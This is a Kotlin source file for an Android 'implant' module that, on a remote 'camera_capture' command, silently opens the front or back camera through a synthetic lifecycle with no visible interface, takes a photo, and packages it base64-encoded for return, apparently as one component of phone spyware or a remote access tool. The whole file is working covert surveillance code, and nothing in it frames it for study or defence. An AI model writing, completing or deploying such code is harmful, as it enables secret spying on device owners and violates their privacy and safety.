package com.platform.agent.modules

import android.content.Context
import android.graphics.Bitmap
import android.graphics.BitmapFactory
import android.graphics.ImageFormat
import android.graphics.Matrix
import android.graphics.Rect
import android.graphics.YuvImage
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.core.ImageProxy
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import com.platform.agent.core.CryptoLayer
import com.platform.agent.core.Logx
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.CountDownLatch
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicReference

object CameraCaptureModule : ImplantModule {
    override val commandName = "camera_capture"

    override fun execute(context: Context, params: JSONObject): JSONObject {

        ModulePermissions.requireCamera(context)?.let { return it }
        val facing = params.optString("facing", "back").lowercase()
        val quality = params.optInt("quality", 80).coerceIn(20, 100)
        val timeoutMs = params.optLong("timeout_ms", 15_000L).coerceIn(5_000L, 30_000L)

        if (!CameraLock.acquireOrPreempt("capture", waitMs = 3000L, preemptStream = true)) {
            return JSONObject()
                .put("ok", false)
                .put("error", "camera_busy")
                .put("holder", CameraLock.currentHolder() ?: "unknown")
                .put("hint", "Camera is busy. Stop camera_stream / camera_video and retry.")
        }

        val latch = CountDownLatch(1)
        val resultRef = AtomicReference(
            JSONObject().put("ok", false).put("error", "capture_timeout")
        )

        val mainExecutor = ContextCompat.getMainExecutor(context)
        mainExecutor.execute {
            try {
                val future = ProcessCameraProvider.getInstance(context)
                future.addListener({
                    var provider: ProcessCameraProvider? = null
                    var lifecycle: CaptureLifecycleOwner? = null
                    try {
                        provider = future.get()
                        lifecycle = CaptureLifecycleOwner().also { it.markResumed() }
                        val imageCapture = ImageCapture.Builder()
                            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                            .build()
                        val selector = if (facing == "front") {
                            CameraSelector.DEFAULT_FRONT_CAMERA
                        } else {
                            CameraSelector.DEFAULT_BACK_CAMERA
                        }

                        provider.unbindAll()
                        provider.bindToLifecycle(lifecycle, selector, imageCapture)

                        // Let CameraX finish opening the camera before takePicture.
                        // Without this settle window, many devices time out with an open camera LED.
                        mainExecutor.execute {
                            try {
                                Thread.sleep(400L)
                            } catch (_: InterruptedException) {
                                Thread.currentThread().interrupt()
                            }
                            try {
                                imageCapture.takePicture(mainExecutor, object : ImageCapture.OnImageCapturedCallback() {
                                    override fun onCaptureSuccess(image: ImageProxy) {
                                        try {
                                            val jpeg = imageProxyToJpeg(image, quality)
                                            resultRef.set(
                                                JSONObject()
                                                    .put("ok", true)
                                                    .put("facing", facing)
                                                    .put("bytes", jpeg.size)
                                                    .put("jpeg_b64", CryptoLayer.b64Encode(jpeg))
                                                    .put("mime_type", "image/jpeg")
                                                    .put("filename", "capture_${System.currentTimeMillis()}.jpg")
                                                    .put("pending", true)
                                            )
                                        } catch (ex: Exception) {
                                            resultRef.set(
                                                JSONObject().put("ok", false).put("error", ex.message ?: "encode_error")
                                            )
                                        } finally {
                                            try {
                                                image.close()
                                            } catch (_: Exception) {
                                            }
                                            cleanup(provider, lifecycle)
                                            latch.countDown()
                                        }
                                    }

                                    override fun onError(exception: ImageCaptureException) {
                                        resultRef.set(
                                            JSONObject().put("ok", false)
                                                .put("error", exception.message ?: "capture_failed")
                                        )
                                        cleanup(provider, lifecycle)
                                        latch.countDown()
                                    }
                                })
                            } catch (ex: Exception) {
                                resultRef.set(
                                    JSONObject().put("ok", false).put("error", ex.message ?: "take_picture_failed")
                                )
                                cleanup(provider, lifecycle)
                                latch.countDown()
                            }
                        }
                    } catch (ex: Exception) {
                        Logx.e("CameraCaptureModule", "camera init failed", ex)
                        resultRef.set(
                            JSONObject().put("ok", false).put("error", ex.message ?: "camera_init_failed")
                        )
                        cleanup(provider, lifecycle)
                        latch.countDown()
                    }
                }, mainExecutor)
            } catch (ex: Exception) {
                resultRef.set(JSONObject().put("ok", false).put("error", ex.message ?: "executor_error"))
                latch.countDown()
            }
        }

        val finished = latch.await(timeoutMs, TimeUnit.MILLISECONDS)
        if (!finished) {
            Logx.w("CameraCaptureModule", "capture timed out after ${timeoutMs}ms")
            // Best-effort unbind so the next call is not stuck.
            try {
                ContextCompat.getMainExecutor(context).execute {
                    try {
                        ProcessCameraProvider.getInstance(context).get().unbindAll()
                    } catch (_: Exception) {
                    }
                }
            } catch (_: Exception) {
            }
        }
        CameraLock.release("capture")
        return resultRef.get()
    }

    private fun cleanup(provider: ProcessCameraProvider?, lifecycle: CaptureLifecycleOwner?) {
        try {
            provider?.unbindAll()
        } catch (_: Exception) {
        }
        try {
            lifecycle?.markDestroyed()
        } catch (_: Exception) {
        }
    }

    private fun imageProxyToJpeg(image: ImageProxy, quality: Int): ByteArray {
        val rawJpeg = if (image.format == ImageFormat.JPEG) {
            val buf = image.planes[0].buffer
            val bytes = ByteArray(buf.remaining())
            buf.get(bytes)
            val bmp = BitmapFactory.decodeByteArray(bytes, 0, bytes.size)
            if (bmp != null) {
                val out = ByteArrayOutputStream()
                bmp.compress(Bitmap.CompressFormat.JPEG, quality, out)
                bmp.recycle()
                out.toByteArray()
            } else {
                bytes
            }
        } else {
            val yBuffer = image.planes[0].buffer
            val uBuffer = image.planes[1].buffer
            val vBuffer = image.planes[2].buffer
            val ySize = yBuffer.remaining()
            val uSize = uBuffer.remaining()
            val vSize = vBuffer.remaining()
            val nv21 = ByteArray(ySize + uSize + vSize)
            yBuffer.get(nv21, 0, ySize)
            vBuffer.get(nv21, ySize, vSize)
            uBuffer.get(nv21, ySize + vSize, uSize)
            val yuv = YuvImage(nv21, ImageFormat.NV21, image.width, image.height, null)
            val out = ByteArrayOutputStream()
            yuv.compressToJpeg(Rect(0, 0, image.width, image.height), quality, out)
            out.toByteArray()
        }
        return rotateJpeg(rawJpeg, image.imageInfo.rotationDegrees, quality)
    }

    private fun rotateJpeg(jpeg: ByteArray, degrees: Int, quality: Int): ByteArray {
        if (degrees == 0) return jpeg
        val src = BitmapFactory.decodeByteArray(jpeg, 0, jpeg.size) ?: return jpeg
        val matrix = Matrix().apply { postRotate(degrees.toFloat()) }
        val rotated = Bitmap.createBitmap(src, 0, 0, src.width, src.height, matrix, true)
        src.recycle()
        val out = ByteArrayOutputStream()
        rotated.compress(Bitmap.CompressFormat.JPEG, quality, out)
        rotated.recycle()
        return out.toByteArray()
    }

    private class CaptureLifecycleOwner : LifecycleOwner {
        private val registry = LifecycleRegistry(this)
        override val lifecycle: Lifecycle get() = registry
        fun markResumed() {
            registry.currentState = Lifecycle.State.RESUMED
        }
        fun markDestroyed() {
            registry.currentState = Lifecycle.State.DESTROYED
        }
    }
}
